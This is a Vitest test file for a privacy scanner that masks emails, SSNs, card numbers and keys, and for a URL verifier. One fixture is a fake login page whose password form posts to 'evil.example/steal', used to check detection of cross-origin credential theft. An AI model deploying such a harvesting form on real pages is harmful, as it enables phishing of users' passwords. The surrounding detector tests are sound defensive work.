import { describe, expect, it } from 'vitest'

import { scanPrivacy, verifyPrivacyText, verifyUrl } from '../src/core/verifier'

describe('privacy scanning', () => {
  it('finds common private patterns and only stores masked values', () => {
    const raw = {
      email: 'alice.smith@example.com',
      ssn: '123-45-6789',
      card: '4111 1111 1111 1111',
      ip: '203.0.113.42',
      key: 'AKIAABCDEFGHIJKLMNOP',
      phone: '+1 555-010-0199',
    }
    const text = [
      `Email ${raw.email}`,
      `SSN ${raw.ssn}`,
      `Card ${raw.card}`,
      `IP ${raw.ip}`,
      `Key ${raw.key}`,
      `Phone ${raw.phone}`,
    ].join('\n')
    const scan = scanPrivacy(text)
    const kinds = new Set(scan.findings.map((finding) => finding.kind))
    expect(kinds.has('email')).toBe(true)
    expect(kinds.has('ssn')).toBe(true)
    expect(kinds.has('card')).toBe(true)
    expect(kinds.has('ip')).toBe(true)
    expect(kinds.has('secret')).toBe(true)
    expect(scan.outcome).toBe('fail')

    const serialized = JSON.stringify(scan)
    for (const value of Object.values(raw)) {
      expect(serialized).not.toContain(value)
    }
    for (const finding of scan.findings) {
      expect(finding.masked).toContain('*')
    }
  })

  it('does not flag an invalid card number', () => {
    const scan = scanPrivacy('Reference 1234 5678 9012 3456 is not a card.')
    expect(scan.findings.some((finding) => finding.kind === 'card')).toBe(false)
  })

  it('passes ordinary text without claiming it is safe', () => {
    const scan = scanPrivacy('The quick brown fox jumps over the lazy dog.')
    expect(scan.findings).toHaveLength(0)
    expect(scan.outcome).toBe('pass')
    expect(scan.confidence).toBeLessThan(1)
    expect(scan.summary).toContain('not proof')
  })

  it('exposes the same findings through the legacy-shaped wrapper', () => {
    const result = verifyPrivacyText('Reach me at bob@example.org')
    expect(result.findings.length).toBeGreaterThan(0)
    expect(result.recommendations.length).toBeGreaterThan(0)
    expect(JSON.stringify(result)).not.toContain('bob@example.org')
  })
})

describe('URL verification', () => {
  it('fails unparseable and non-http URLs without fetching', async () => {
    const invalid = await verifyUrl('not a url')
    expect(invalid.outcome).toBe('fail')
    expect(invalid.networkUsed).toBe(false)

    const ftp = await verifyUrl('ftp://example.com/file')
    expect(ftp.outcome).toBe('fail')
    expect(ftp.evidence.some((item) => item.title === 'Protocol')).toBe(true)
  })

  it('refuses private and loopback targets', async () => {
    const result = await verifyUrl('http://127.0.0.1/admin')
    expect(result.outcome).toBe('fail')
    expect(result.networkUsed).toBe(false)
    expect(result.threats).toContain('Private or loopback address')
  })

  it('stays inconclusive when no fetch was allowed', async () => {
    const result = await verifyUrl('https://example.com/article')
    expect(result.outcome).toBe('inconclusive')
    expect(result.networkUsed).toBe(false)
    expect(result.limitations.join(' ')).toContain('No network request')
  })

  it('reports a blocked fetch honestly', async () => {
    const result = await verifyUrl('https://example.com', {
      allowFetch: true,
      fetcher: async () => ({ ok: false, error: 'blocked-private-address' }),
    })
    expect(result.outcome).toBe('fail')
    expect(result.networkUsed).toBe(true)
    expect(result.summary).toContain('private')
  })

  it('stays inconclusive on timeout', async () => {
    const result = await verifyUrl('https://example.com', {
      allowFetch: true,
      fetcher: async () => ({ ok: false, error: 'timeout' }),
    })
    expect(result.outcome).toBe('inconclusive')
    expect(result.networkUsed).toBe(true)
  })

  it('passes a fetched page with no local red flag, without overclaiming', async () => {
    const html = `<html><head><title>Example Article</title></head><body><p>${'Readable content. '.repeat(10)}</p></body></html>`
    const result = await verifyUrl('https://example.com/article', {
      allowFetch: true,
      fetcher: async () => ({
        ok: true,
        status: 200,
        finalUrl: 'https://example.com/article',
        contentType: 'text/html',
        text: html,
      }),
    })
    expect(result.outcome).toBe('pass')
    expect(result.networkUsed).toBe(true)
    expect(result.summary).toContain('not a safety guarantee')
  })

  it('fails a page with a cross-origin password form', async () => {
    const html = `<html><title>Sign in</title><body><form action="https://evil.example/steal"><input type="password"></form><p>Verify your account ${'x'.repeat(80)}</p></body></html>`
    const result = await verifyUrl('https://example.com/login', {
      allowFetch: true,
      fetcher: async () => ({
        ok: true,
        status: 200,
        finalUrl: 'https://example.com/login',
        contentType: 'text/html',
        text: html,
      }),
    })
    expect(result.outcome).toBe('fail')
    expect(result.threats).toContain('Credentials posted cross-origin')
  })

  it('never copies raw page text into the result', async () => {
    const marker = 'RAW_PAGE_MARKER_123'
    const html = `<html><title>Quiet page</title><body><p>${marker} ${'Readable content. '.repeat(10)}</p></body></html>`
    const result = await verifyUrl('https://example.com/quiet', {
      allowFetch: true,
      fetcher: async () => ({
        ok: true,
        status: 200,
        finalUrl: 'https://example.com/quiet',
        contentType: 'text/html',
        text: html,
      }),
    })
    expect(JSON.stringify(result)).not.toContain(marker)
  })
})
